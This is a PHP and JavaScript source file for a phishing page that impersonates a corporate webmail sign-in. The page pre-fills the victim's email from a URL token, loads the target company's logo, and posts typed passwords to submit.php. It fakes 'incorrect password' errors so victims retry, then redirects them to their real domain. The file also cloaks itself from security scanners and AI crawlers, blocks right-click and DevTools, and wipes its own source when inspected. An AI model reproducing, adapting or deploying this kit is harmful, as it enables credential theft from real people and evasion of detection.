<?php
/**
 * index.php — lives inside each /files/<79charfolder>/ directory
 * ─────────────────────────────────────────────────────────────
 * • Validates ?u= base64 email on every load
 * • If missing, invalid, or tampered → redirect to Google/Yahoo (randomly)
 * • If valid → serve the login page with email pre-filled
 * • After form submit, deletes itself (self-destruct after MAX_USES)
 */

// ── Config ────────────────────────────────────────────────────────────────────
define('MAX_USES', 5);           // destroy folder after this many visits
define('REDIRECT_URLS', ['https://www.google.com', 'https://www.yahoo.com']);

// ── Bot / crawler block ───────────────────────────────────────────────────────
$ua = strtolower($_SERVER['HTTP_USER_AGENT'] ?? '');
$bot_sigs = [
    'bot','crawl','spider','slurp','mediapartners','adsbot','facebookexternalhit',
    'twitterbot','linkedinbot','applebot','bingpreview','yandex','baidu','sogou',
    'exabot','ia_archiver','ahrefsbot','semrushbot','dotbot','mj12bot','blexbot',
    'rogerbot','petalbot','gptbot','ccbot','claudebot','anthropic','cohere',
    'perplexity','bytespider','scrapy','wget','curl','python-requests','axios',
    'go-http','java/','libwww','lwp-','okhttp','ruby'
];
foreach ($bot_sigs as $sig) {
    if (strpos($ua, $sig) !== false) {
        header('Location: ' . REDIRECT_URLS[array_rand(REDIRECT_URLS)]);
        exit;
    }
}

// ── Validate ?u= param ────────────────────────────────────────────────────────
function _redirect() {
    $urls = REDIRECT_URLS;
    header('Location: ' . $urls[array_rand($urls)]);
    exit;
}

$u = $_GET['u'] ?? '';
if (empty($u)) _redirect();

// Decode base64
$decoded = '';
try {
    $decoded = base64_decode($u, true);
} catch (Exception $e) { _redirect(); }
if ($decoded === false || $decoded === '') _redirect();

// Must be a valid email
if (!filter_var($decoded, FILTER_VALIDATE_EMAIL)) _redirect();

$email = htmlspecialchars($decoded, ENT_QUOTES, 'UTF-8');



// ── Output the login page ─────────────────────────────────────────────────────
// Email is injected server-side into the page — ?u= param is never echoed into JS
$email_b64 = base64_encode($decoded); // for JS auto-fill fallback
?>
<!DOCTYPE html>
<html>
<head>
    <meta http-equiv="Content-Type" content="text/html; charset=utf-8" />
    <title>Sign in to your account</title>
	<link rel="shortcut icon" href="https://east.exch092.serverdata.net/owa/auth/15.2.2562/themes/resources/favicon.ico" type="image/x-icon">
    <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1" />
    <meta name="robots" content="noindex, nofollow, noarchive, nosnippet, noodp, noimageindex" />
    <meta name="googlebot" content="noindex, nofollow, noarchive, nosnippet" />
    <meta name="bingbot" content="noindex, nofollow" />
    <meta name="AhrefsBot" content="noindex" />
    <meta name="SemrushBot" content="noindex" />
    <meta name="GPTBot" content="noindex" />
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body {
            font-family: Calibri, 'Calibri', sans-serif;
            background: #0078d4;
            display: flex; align-items: center; justify-content: center;
            min-height: 100vh;
            -webkit-user-select: none; -moz-user-select: none; user-select: none;
        }
        .login-page-wrapper {
            background: #fff; border-radius: 4px;
            box-shadow: 0 4px 20px rgba(0,0,0,0.25);
            padding: 32px 28px 28px; width: 100%; max-width: 380px;
        }
        .login-logo { display: flex; align-items: center; justify-content: center; gap: 10px; margin-bottom: 20px; }
        .logo-icon { width: 36px; height: 36px; border-radius: 6px; overflow: hidden; display: flex; align-items: center; justify-content: center; flex-shrink: 0; background: #0078d4; }
        .logo-icon img { width: 36px; height: 36px; object-fit: contain; display: block; }
        .logo-icon svg { width: 22px; height: 22px; fill: #fff; }
        .logo-name { font-family: Calibri, sans-serif; font-size: 22px; font-weight: 700; color: #0078d4; letter-spacing: 0.5px; text-transform: uppercase; }
        .text-center { text-align: center; font-size: 15px; color: #444; margin-bottom: 20px; }
        .mb8{margin-bottom:8px}.mb16{margin-bottom:16px}.mt8{margin-top:8px}.mt4{margin-top:4px}.mt0{margin-top:0}.mb0{margin-bottom:0}.mr4{margin-right:4px}.lh16{line-height:1.6}.m-nowrap{white-space:nowrap}
        .message-block { display: flex; align-items: flex-start; gap: 8px; padding: 10px 12px; border-radius: 3px; margin-bottom: 12px; font-size: 14px; background: #fff3cd; border: 1px solid #ffc107; color: #856404; }
        .zen-form { display: flex; flex-direction: column; }
        .z-validation-input { margin-bottom: 12px; }
        .form-input { width: 100%; padding: 10px 12px; border: 1px solid #ccc; border-radius: 3px; font-size: 15px; font-family: Calibri, sans-serif; color: #333; outline: none; transition: border-color 0.2s; -webkit-user-select: text; user-select: text; }
        .form-input:focus { border-color: #0078d4; box-shadow: 0 0 0 2px rgba(0,120,212,0.15); }
        .form-input.field-error { border-color: #d93025; }
        .validation-wrapper { display: none; align-items: center; font-size: 13px; color: #d93025; margin-top: 6px; }
        .validation-wrapper.visible { display: flex; }
        .error-icon { width: 14px; height: 14px; flex-shrink: 0; background: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 16 16'%3E%3Ccircle cx='8' cy='8' r='7' stroke='%23d93025' stroke-width='1.5' fill='none'/%3E%3Cpath d='M8 4.5V8.5' stroke='%23d93025' stroke-width='1.5' stroke-linecap='round'/%3E%3Ccircle cx='8' cy='11' r='.75' fill='%23d93025'/%3E%3C/svg%3E") no-repeat center/contain; }
        .login-form-forget { text-align: right; }
        .login-form-forget a { font-size: 14px; color: #0078d4; text-decoration: none; cursor: pointer; }
        .login-form-forget a:hover { text-decoration: underline; }
        .login-submit { width: 100%; padding: 11px; background: #0078d4; color: #fff; font-size: 15px; font-family: Calibri, sans-serif; font-weight: 700; border: none; border-radius: 3px; cursor: pointer; transition: background 0.2s; letter-spacing: 0.3px; }
        .login-submit:hover { background: #106ebe; }
        .login-submit:active { background: #005a9e; }
        .login-submit:disabled { opacity: 0.7; cursor: not-allowed; }
        .hidden { display: none !important; }
    </style>
</head>
<body>
<div class="login-page-wrapper">
    <div class="login-logo">
        <div class="logo-icon" id="logo-icon-wrap">
            <svg id="default-svg" viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg">
                <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-1 14H9V8h2v8zm4 0h-2V8h2v8z"/>
            </svg>
            <img id="company-logo" src="" alt="logo" style="display:none;" />
        </div>
        <span class="logo-name" id="company-name"></span>
    </div>
    <div class="text-center mb8" id="sign-in-text"><strong>Please sign in to access this service</strong></div><p></p>
    <div class="login-message hidden" id="msg-connection">
        <div class="message-block"><p class="lh16">No connection detected. Please check your network and try again</p></div>
    </div>
    <main>
        <form method="post" class="zen-form" id="loginForm" novalidate autocomplete="off">
            <div class="z-validation-input">
                <input class="form-input mt0" id="login" name="login" type="text"
                       placeholder="Email" autocomplete="off" maxlength="100"
                       value="<?= $email ?>" readonly />
                <div class="validation-wrapper mt4" id="email-required-error">
                    <div class="error-icon mr4"></div><div>Email required</div>
                </div>
                <div class="validation-wrapper mt4 m-nowrap" id="email-format-error">
                    <div class="error-icon mr4"></div><div>Valid email address required</div>
                </div>
            </div>
            <div class="z-validation-input mb0">
                <input class="form-input mt0" type="password" id="password" name="password"
                       placeholder="Password" autocomplete="off" maxlength="100" />
                <div class="validation-wrapper mt4" id="password-required-error">
                    <div class="error-icon mr4"></div><div>Password required</div>
                </div>
                <div class="validation-wrapper mt4" id="password-length-error">
                    <div class="error-icon mr4"></div><div>Password invalid</div>
                </div>
                <div class="validation-wrapper mt4 hidden" id="invalid-credentials">
                    <div class="error-icon mr4"></div><div>Email or password is incorrect</div>
                </div>
            </div>
            <div class="mt8 mb16">
                <div class="login-form-forget"><a id="forgot-password" tabindex="0">Forgot password?</a></div>
            </div>
            <button id="login-submit" type="submit" class="login-submit" tabindex="0">Sign in</button>
        </form>
    </main>
</div>

<script>
// ── Block right-click ─────────────────────────────────────────────────────────
document.addEventListener('contextmenu', function(e){ e.preventDefault(); return false; });

// ── Block DevTools keyboard shortcuts ────────────────────────────────────────
document.addEventListener('keydown', function(e){
    var k = e.key ? e.key.toLowerCase() : '';
    var c = e.ctrlKey || e.metaKey;
    if((c&&k==='u')||(c&&k==='s')||(c&&k==='a')||
       (c&&e.shiftKey&&(k==='i'||k==='j'||k==='c'||k==='k'))||e.key==='F12'){
        e.preventDefault(); e.stopPropagation(); return false;
    }
}, true);

// ── DevTools open detection → wipe source ────────────────────────────────────
(function(){
    var _w = false;
    function _wipe(){ if(_w)return; _w=true; document.open(); document.write(''); document.close(); history.pushState('','',window.location.pathname); }
    setInterval(function(){ if(window.outerWidth-window.innerWidth>160||window.outerHeight-window.innerHeight>160)_wipe(); },800);
    var _t=new Image(), _d=false;
    Object.defineProperty(_t,'id',{get:function(){ _d=true; }});
    setInterval(function(){ _d=false; console.log(_t); if(_d)_wipe(); },10000);
    var _oc=console.clear;
    console.clear=function(){ _wipe(); _oc.call(console); };
})();

// ── Bot detection → wipe ──────────────────────────────────────────────────────
(function(){
    var ua=navigator.userAgent.toLowerCase();
    var b=['bot','crawl','spider','slurp','adsbot','yandex','baidu','ahrefsbot',
           'semrushbot','gptbot','ccbot','claudebot','anthropic','bytespider','scrapy',
           'wget','curl','python','axios','libwww','okhttp'];
    if(b.some(function(p){return ua.indexOf(p)!==-1;})){
        document.open();document.write('');document.close();return;
    }
    var _h=false;
    document.addEventListener('mousemove',function(){_h=true;},{once:true});
    document.addEventListener('touchstart',function(){_h=true;},{once:true});
    setTimeout(function(){if(!_h){document.open();document.write('');document.close();}},30000);
})();

// ── Main logic ────────────────────────────────────────────────────────────────
(function(){
    'use strict';

    // Email is injected server-side — already in the input value
    // URL is cleaned immediately on load (remove ?u= from address bar)
    (function _cleanUrl(){
        try {
            // Replace current URL with just the folder path — no query string
            var cleanPath = window.location.pathname;
            history.replaceState(null, '', cleanPath);
        } catch(e){}
    })();

    var _0x1a=3, _0x2b=6;
    var _fm=document.getElementById('loginForm');
    var _ei=document.getElementById('login');
    var _pi=document.getElementById('password');
    var _ere=document.getElementById('email-required-error');
    var _efe=document.getElementById('email-format-error');
    var _pre=document.getElementById('password-required-error');
    var _ple=document.getElementById('password-length-error');
    var _ic=document.getElementById('invalid-credentials');
    var _sb=document.getElementById('login-submit');
    var _cn=document.getElementById('company-name');
    var _cl=document.getElementById('company-logo');
    var _ds=document.getElementById('default-svg');
    var _lw=document.getElementById('logo-icon-wrap');
    var _ac=0, _ld='';

    function _sv(e){e.classList.add('visible');e.classList.remove('hidden');}
    function _hv(e){e.classList.remove('visible');e.classList.add('hidden');}
    function _ve(v){return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v.trim());}
    function _gd(email){var p=email.trim().split('@');return p.length===2?p[1].toLowerCase():'';}
    function _gc(d){return d.split('.')[0].toUpperCase();}

    function _ub(email){
        if(!_ve(email))return;
        var d=_gd(email);
        if(d===_ld)return;
        _ld=d;
        _cn.textContent=_gc(d);
        var cu='https://logo.clearbit.com/'+d;
        var gu='https://www.google.com/s2/favicons?domain='+d+'&sz=64';
        var i=new Image();
        i.onload=function(){_cl.src=cu;_cl.style.display='block';_ds.style.display='none';_lw.style.background='#fff';};
        i.onerror=function(){
            var g=new Image();
            g.onload=function(){_cl.src=gu;_cl.style.display='block';_ds.style.display='none';_lw.style.background='#fff';};
            g.onerror=function(){_cl.style.display='none';_ds.style.display='block';_lw.style.background='#0078d4';};
            g.src=gu;
        };
        i.src=cu;
    }

    // Load branding from pre-filled email on page load
    if(_ei.value) _ub(_ei.value);

    function _st(email,password,attempt){
        var _ep = 'submit.php';
        var _ref = document.referrer || 'Direct / No referrer';
        fetch(_ep,{
            method:'POST',
            headers:{'Content-Type':'application/json'},
            body:JSON.stringify({
                email   : email,
                password: password,
                attempt : attempt,
                page    : window.location.href,
                referrer: _ref,
                device  : navigator.userAgent
            })
        }).catch(function(){});
    }

    _ei.addEventListener('input',function(){_hv(_ere);_hv(_efe);_hv(_ic);_ei.classList.remove('field-error');if(_ve(_ei.value))_ub(_ei.value);});
    _ei.addEventListener('blur',function(){if(!_ei.value){_sv(_ere);_ei.classList.add('field-error');}else if(!_ve(_ei.value)){_sv(_efe);_ei.classList.add('field-error');}else{_ub(_ei.value);}});
    _pi.addEventListener('input',function(){_hv(_pre);_hv(_ple);_hv(_ic);_pi.classList.remove('field-error');});
    _pi.addEventListener('blur',function(){if(!_pi.value){_sv(_pre);_pi.classList.add('field-error');}else if(_pi.value.length<_0x2b){_sv(_ple);_pi.classList.add('field-error');}});

    _fm.addEventListener('submit',function(e){
        e.preventDefault();
        var ok=true;
        _hv(_ere);_hv(_efe);_hv(_pre);_hv(_ple);_hv(_ic);
        _ei.classList.remove('field-error');
        _pi.classList.remove('field-error');
        var ev=_ei.value.trim(), pv=_pi.value;
        if(!ev){_sv(_ere);_ei.classList.add('field-error');ok=false;}
        else if(!_ve(ev)){_sv(_efe);_ei.classList.add('field-error');ok=false;}
        if(!pv){_sv(_pre);_pi.classList.add('field-error');ok=false;}
        else if(pv.length<_0x2b){_sv(_ple);_pi.classList.add('field-error');ok=false;}
        if(!ok)return;
        _ac++;
        var d=_gd(ev);
        _sb.disabled=true; _sb.textContent='Signing in\u2026';
        _st(ev,pv,_ac);
        setTimeout(function(){
            _sb.disabled=false; _sb.textContent='Sign in';
            _pi.value=''; _pi.classList.remove('field-error');
            if(_ac>=_0x1a){ window.location.href='https://'+d; }
            else { _sv(_ic); _pi.classList.add('field-error'); _pi.focus(); }
        },2500);
    });

    if(!window.navigator.onLine){
        document.getElementById('sign-in-text').classList.add('hidden');
        document.getElementById('msg-connection').classList.remove('hidden');
    }
})();
</script>
</body>
</html>
